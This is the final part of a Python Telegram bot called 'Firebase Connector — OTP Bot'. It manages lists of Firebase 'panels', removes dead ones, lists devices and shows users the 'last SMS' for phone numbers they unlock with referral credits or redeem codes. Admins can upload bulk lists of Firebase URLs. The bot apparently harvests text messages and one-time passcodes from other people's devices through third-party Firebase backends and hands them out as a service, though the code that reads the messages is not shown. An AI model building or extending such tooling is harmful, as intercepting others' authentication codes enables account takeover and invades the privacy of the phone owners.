    USER_IDS_FILE,
    MAINTENANCE_FILE,
    GLOBAL_FB_FILE,
    GLOBAL_DEVICE_CACHE_FILE,
    CAPTCHA_STATE_FILE,
    REFERRAL_DB_FILE,
    SEEN_NUMBERS_FILE,
    BANNED_USERS_FILE,
    WELCOME_IMAGE_FILE,
]

def _cleanup_legacy_and_temp_files():
    import shutil
    # Save consolidated data first so zero important data is ever lost
    _save_all_data_single_file(force=True)
    for path in LEGACY_SIDE_FILES:
        if path and path != ALL_DATA_FILE and os.path.exists(path):
            try:
                os.remove(path)
            except Exception:
                pass
    # Remove .tmp files and __pycache__ folders to keep hosting storage clean
    try:
        for entry in os.listdir("."):
            if entry.endswith(".tmp") or entry == "__pycache__":
                if os.path.isdir(entry):
                    shutil.rmtree(entry, ignore_errors=True)
                else:
                    try:
                        os.remove(entry)
                    except Exception:
                        pass
    except Exception:
        pass

def _auto_clear_runtime_caches():
    if "_get_ram_usage_mb" in globals() and _get_ram_usage_mb() > 85.0:
        user_sessions.clear()
        seen_numbers_registry.clear()
        if isinstance(global_device_cache, dict):
            global_device_cache["devices"] = {}
            global_device_cache["per_fb"] = {}
        gc.collect()
    # Clear temporary RAM device cache & stale user sessions while keeping core data intact
    if isinstance(global_device_cache, dict):
        global_device_cache["devices"] = {}
        global_device_cache["per_fb"] = {}
    if len(_last_user_action_ts) > 500:
        _last_user_action_ts.clear()
    if len(seen_numbers_registry) > 5000:
        keep = list(seen_numbers_registry)[-2500:]
        seen_numbers_registry.clear()
        seen_numbers_registry.update(keep)
    # Trim inactive user_sessions (users not currently running SMS monitor)
    for uid_k in list(user_sessions.keys()):
        if uid_k not in sms_monitor_state and uid_k not in ADMIN_IDS:
            user_sessions.pop(uid_k, None)
    gc.collect()


def _ensure_single_instance():
    pid_file = "mistyotp.pid"
    try:
        if os.path.exists(pid_file):
            with open(pid_file, "r", encoding="utf-8") as fh:
                old_pid = int((fh.read() or "0").strip())
            if old_pid > 0 and old_pid != os.getpid():
                try:
                    os.kill(old_pid, 0)
                    print(f"[SINGLE-INSTANCE] Another instance ({old_pid}) is already running. Exiting.", flush=True)
                    raise SystemExit(0)
                except OSError:
                    pass
        with open(pid_file, "w", encoding="utf-8") as fh:
            fh.write(str(os.getpid()))
    except SystemExit:
        raise
    except Exception:
        pass


# ============================================================
# ULTRA-LIGHT AUTOMATIC DEAD FIREBASE CLEANER (3-STRIKE SAFE)
# ============================================================
_fb_dead_strikes: Dict[str, int] = {}
_fb_clean_cursor: int = 0
AUTO_DEAD_FB_INTERVAL = 1800  # Check 6 panels gently every 30 minutes

async def _auto_purge_dead_firebases_step(bot=None):
    global _fb_clean_cursor, global_fb_list
    if not global_fb_list:
        return
    total = len(global_fb_list)
    if _fb_clean_cursor >= total:
        _fb_clean_cursor = 0
    batch = global_fb_list[_fb_clean_cursor:_fb_clean_cursor + 6]
    _fb_clean_cursor += len(batch)

    sess_http = await get_shared_session()
    removed_tags = []
    for url, tag in batch:
        try:
            ok = await _probe_single_fb_fast(sess_http, url)
        except Exception:
            ok = None
        if ok:
            _fb_dead_strikes.pop(url, None)
            dead_fb_tags.discard(tag)
        else:
            strikes = _fb_dead_strikes.get(url, 0) + 1
            _fb_dead_strikes[url] = strikes
            if strikes >= 3:
                dead_fb_tags.add(tag)
                removed_tags.append((url, tag))
        await asyncio.sleep(0.25)

    if removed_tags:
        dead_urls = {u for u, _ in removed_tags}
        global_fb_list = [(u, t) for u, t in global_fb_list if u not in dead_urls]
        for u in dead_urls:
            _fb_dead_strikes.pop(u, None)
        dead_fb_tags.clear()
        _retag_global_firebases()
        _save_global_firebases()
        gc.collect()
        target_bot = bot or bot_instance
        if target_bot:
            summary = ", ".join(t for _, t in removed_tags)
            for aid in ADMIN_IDS:
                try:
                    await target_bot.send_message(
                        chat_id=aid,
                        text=f"🧹 <b>Auto-Cleaned Dead Firebases</b>\n• Removed: <code>{html_escape(summary)}</code>\n• Remaining: <b>{len(global_fb_list)}</b>",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass

async def _auto_dead_fb_loop(bot):
    await asyncio.sleep(45)
    while True:
        try:
            await _auto_purge_dead_firebases_step(bot)
            await asyncio.sleep(AUTO_DEAD_FB_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.warning("auto dead fb cleaner error: %s", exc)
            await asyncio.sleep(AUTO_DEAD_FB_INTERVAL)


REPLY_KB_LABELS = {
    BTN_GEN_NUMBER,
    BTN_MY_ACCOUNT,
    BTN_REDEEM_CODE,
    BTN_TOP_REF,
    BTN_LAST_SMS,
    BTN_REFRESH_SMS,
    BTN_STOP_MON,
    BTN_MAIN_MENU,
    BTN_ADMIN_PANEL,
}


async def reply_keyboard_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    msg = update.effective_message
    if not user or not msg:
        return
    uid = user.id
    raw_txt = (msg.text or "").strip()
    if raw_txt not in REPLY_KB_LABELS:
        return

    if uid in banned_users and uid not in ADMIN_IDS:
        await msg.reply_text("🚫 You are banned.", reply_markup=main_reply_kb(uid))
        return

    if maintenance_mode and uid not in ADMIN_IDS:
        await msg.reply_text("🛠️ Bot Maintenance Mode ON.", reply_markup=main_reply_kb(uid))
        return

    is_gen_btn = (raw_txt == BTN_GEN_NUMBER)
    allowed_spam, spam_msg = _anti_spam_check(uid, is_gen=is_gen_btn)
    if not allowed_spam:
        await msg.reply_text(spam_msg, reply_markup=main_reply_kb(uid))
        return

    if raw_txt == BTN_MAIN_MENU:
        stop_sms_monitor(uid)
        await _send_main_menu(context, msg.chat_id, user.first_name or "User", uid)
        await msg.reply_text("🏠 Main Menu", reply_markup=main_reply_kb(uid))
        return

    if raw_txt == BTN_MY_ACCOUNT:
        if uid not in ADMIN_IDS and REQUIRED_CHANNELS and not await check_force_join(context.bot, uid):
            await msg.reply_text("⚠️ Pehle saare channels join karo aur /start bhejo.", reply_markup=main_reply_kb(uid))
            return
        await msg.reply_text(
            _build_my_account_text(uid, user.first_name or "User"),
            parse_mode="HTML",
            reply_markup=main_reply_kb(uid),
        )
        return

    if raw_txt == BTN_REDEEM_CODE:
        context.user_data["awaiting_redeem"] = True
        await msg.reply_text(
            "🎟️ <b>REDEEM CODE</b>\n\nApna redeem code bhejein (e.g. <code>VIP5</code>):",
            parse_mode="HTML",
            reply_markup=main_reply_kb(uid),
        )
        return

    if raw_txt == BTN_TOP_REF:
        await msg.reply_text(
            _build_leaderboard_text(),
            parse_mode="HTML",
            reply_markup=main_reply_kb(uid),
        )
        return

    if raw_txt == BTN_GEN_NUMBER:
        if uid not in ADMIN_IDS and REQUIRED_CHANNELS and not await check_force_join(context.bot, uid):
            await msg.reply_text("⚠️ Pehle saare channels join karo aur /start bhejo.", reply_markup=main_reply_kb(uid))
            return
        touch_sms_monitor(uid)
        await _run_generate_number_core(context.bot, msg.chat_id, uid, user.first_name or "User", context)
        return

    if raw_txt in (BTN_LAST_SMS, BTN_REFRESH_SMS):
        touch_sms_monitor(uid)
        await _send_last_sms_reply_kb(context.bot, msg.chat_id, uid)
        return

    if raw_txt == BTN_STOP_MON:
        stop_sms_monitor(uid)
        await msg.reply_text("⛔ SMS Monitor stopped.", reply_markup=main_reply_kb(uid))
        return

    if raw_txt == BTN_ADMIN_PANEL:
        if uid in ADMIN_IDS:
            await admin_cmd(update, context)
        else:
            await msg.reply_text("⛔ Admin only.", reply_markup=main_reply_kb(uid))
        return


async def _skip_group1_if_reply_btn(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.effective_message
    if msg and (msg.text or "").strip() in REPLY_KB_LABELS:
        raise ApplicationHandlerStop()

def main():
    global bot_instance
    _ensure_single_instance()
    print("=" * 60)
    print("  Firebase Connector — OTP Bot FINAL")
    print(f"  Max Firebases: {MAX_FIREBASES}")
    print(f"  Global FBs: {len(global_fb_list)}")
    print(f"  Force-join: {len(REQUIRED_CHANNELS)}")
    print(f"  Captcha: {'ON' if captcha_enabled else 'OFF'}")
    print(f"  Referral: 1 refer = +{REFERRAL_CREDITS} credits (1 number = 1 credit)")
    print(f"  SMS Monitor idle timeout: {SMS_MONITOR_IDLE_TIMEOUT // 60} minutes")
    print("=" * 60)

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .connect_timeout(30.0)
        .read_timeout(30.0)
        .write_timeout(30.0)
        .pool_timeout(30.0)
        .get_updates_connect_timeout(30.0)
        .get_updates_read_timeout(35.0)
        .build()
    )

    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("redeem", redeem_cmd))
    app.add_handler(CommandHandler("me", me_cmd))
    app.add_handler(CommandHandler("topref", topref_cmd))
    app.add_handler(CommandHandler("health", health_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(CallbackQueryHandler(
        admin_callback,
        pattern=r"^admin_(back|stats|channels|add_channel|add_firebase|manage_fb|broadcast|toggle_maintenance|toggle_captcha|remove_channel:\d+|fb_refresh:\d+|fb_delete:\d+|fb_info:\d+|gift_access|gift_single|gift_all|redeem_menu|create_redeem|clear_redeems|bulk_fb|revoke_ban|clean_dead_fb|export_data|restore_data|set_welcome_img|health)$"))
    app.add_handler(CallbackQueryHandler(generate_number_callback,
                                          pattern="^generate_number$"))
    app.add_handler(CallbackQueryHandler(
        menu_callback,
        pattern=r"^(device_list|menu_back|dev:.+|sms_refresh:.+|sms:.+|smsmon:.+|smsmon_stop:.+|force_verify|scan_active|scan_fb:\d+|delete_fb:\d+|fbnoop:\d+|noop|devpage:\d+|manage_firebase|captcha_ans:.+|user_my_account|user_leaderboard|user_redeem_prompt)$"))
    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND & filters.ChatType.PRIVATE,
        reply_keyboard_handler), group=0)
    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND & filters.ChatType.PRIVATE,
        _skip_group1_if_reply_btn), group=0)
    app.add_handler(MessageHandler(
        filters.TEXT & ~filters.COMMAND & filters.ChatType.PRIVATE,
        text_router), group=1)
    app.add_handler(MessageHandler(
        filters.PHOTO & filters.ChatType.PRIVATE,
        admin_photo_welcome_handler))
    app.add_handler(MessageHandler(
        filters.Document.MimeType("text/plain") | filters.Document.MimeType("application/json") | filters.Document.FileExtension("txt") | filters.Document.FileExtension("json"),
        txt_firebase_doc_handler))
    app.add_error_handler(_telegram_error_handler)

    async def _post_init(application):
        global bot_instance, BOT_USERNAME
        bot_instance = application.bot
        try:
            me = await application.bot.get_me()
            BOT_USERNAME = me.username or "YourBot"
            logger.info("Bot username cached: @%s", BOT_USERNAME)
        except Exception as exc:
            logger.warning("could not cache bot username: %s", exc)
            BOT_USERNAME = "YourBot"
        application.bot_data["maintenance_task"] = asyncio.create_task(
            _maintenance_loop(application.bot))
        application.bot_data["device_refresh_task"] = asyncio.create_task(
            _global_device_refresh_loop())
        application.bot_data["dead_fb_clean_task"] = asyncio.create_task(
            _auto_dead_fb_loop(application.bot))

    async def _post_stop_with_cleanup(application):
        task = application.bot_data.pop("maintenance_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        task = application.bot_data.pop("device_refresh_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        task = application.bot_data.pop("dead_fb_clean_task", None)
        if task and not task.done():
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        await _post_stop(application)

    app.post_init = _post_init
    app.post_shutdown = _post_stop_with_cleanup
    print("Bot running...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True, poll_interval=0.5, timeout=20, bootstrap_retries=-1)


if __name__ == "__main__":
    import time as _t
    while True:
        try:
            main()
            break
        except KeyboardInterrupt:
            break
        except Exception as _exc:
            _record_crash_flag(_exc)
            print(f"[AUTO-RECOVER] main() crashed: {_exc} — restarting in 2s...", flush=True)
            _t.sleep(2)
